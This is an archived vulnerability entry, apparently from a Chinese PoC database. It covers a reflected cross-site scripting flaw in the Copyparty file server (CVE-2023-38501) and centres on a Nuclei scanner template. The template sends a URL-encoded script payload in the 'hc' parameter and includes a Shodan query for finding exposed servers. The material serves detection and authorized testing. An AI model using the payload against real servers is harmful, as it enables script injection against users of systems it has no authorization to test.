---
title: 'copyparty-xss: Copyparty v1.8.6 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Copyparty v1.8.6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/copyparty-xss.yaml
biupoc_url: https://poc.biu.life/ti/KNLnFn07qh3qAsa4q_iIVJMhBE7BUCttxFMujZrCdUwVWVXi8wtw-GuWwUdu7GLaThMWBPYVKMQnDmfVRxPxy4fmt0PKjss
references:
- https://www.exploit-db.com/exploits/51635
- https://pentest-tools.com/vulnerabilities-exploits/copyparty-v186-cross-site-scripting_2980
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/copyparty-xss.yaml
- https://github.com/advisories/GHSA-cw7j-v52w-fp5r
- https://nvd.nist.gov/vuln/detail/CVE-2023-38501
- https://packetstormsecurity.com/files/173821/Copyparty-1.8.6-Cross-Site-Scripting.html
- https://github.com/9001/copyparty/releases/tag/v1.8.6
- https://github.com/9001/copyparty/commit/007d948cb982daa05bc6619cd20ee55b7e834c38
---

# copyparty-xss: Copyparty v1.8.6 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KNLnFn07qh3qAsa4q_iIVJMhBE7BUCttxFMujZrCdUwVWVXi8wtw-GuWwUdu7GLaThMWBPYVKMQnDmfVRxPxy4fmt0PKjss) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Copyparty v1.8.6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Copyparty is a portable file server. Versions prior to 1.8.6 are subject to a reflected cross-site scripting (XSS) Attack. The vulnerability in the application's web interface could allow an attacker to execute malicious javascript code by tricking users into accessing a malicious link.

## PoC

```yaml
id: copyparty-xss

info:
  name: Copyparty v1.8.6 - Cross-Site Scripting
  author: theamanrawat
  severity: medium
  description: |
    Copyparty is a portable file server. Versions prior to 1.8.6 are subject to a reflected cross-site scripting (XSS) Attack. The vulnerability in the application's web interface could allow an attacker to execute malicious javascript code by tricking users into accessing a malicious link.
  remediation: Upgrade to the latest version to mitigate this vulnerability.
  reference:
    - https://github.com/9001/copyparty/security/advisories/GHSA-cw7j-v52w-fp5r
  classification:
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"copyparty"
  tags: copyparty,xss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?hc=%22%3E%3Cscript%3Ealert(document.domain)%3C/script%3E"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<a href="/"><script>alert(document.domain)</script>'
          - 'choose your OS'
        condition: and

      - type: word
        part: header
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 4a0a0047304502206d364b892f6efdf14378c29ec6f1f563f3dd359c71cb2879752b4ad1e6fbf9890221008b060dd185d7cb6dd85203acb2bc45402f876f2f1ba8b24d5696c541e3863676:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_copyparty-xss-copyparty-v1-8-6-cross-site-scripting.yaml`](../../pocs/2025/2025_copyparty-xss-copyparty-v1-8-6-cross-site-scripting.yaml)


## 参考链接

- https://www.exploit-db.com/exploits/51635
- https://pentest-tools.com/vulnerabilities-exploits/copyparty-v186-cross-site-scripting_2980
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/copyparty-xss.yaml
- https://github.com/advisories/GHSA-cw7j-v52w-fp5r
- https://nvd.nist.gov/vuln/detail/CVE-2023-38501
- https://packetstormsecurity.com/files/173821/Copyparty-1.8.6-Cross-Site-Scripting.html
- https://github.com/9001/copyparty/releases/tag/v1.8.6
- https://github.com/9001/copyparty/commit/007d948cb982daa05bc6619cd20ee55b7e834c38
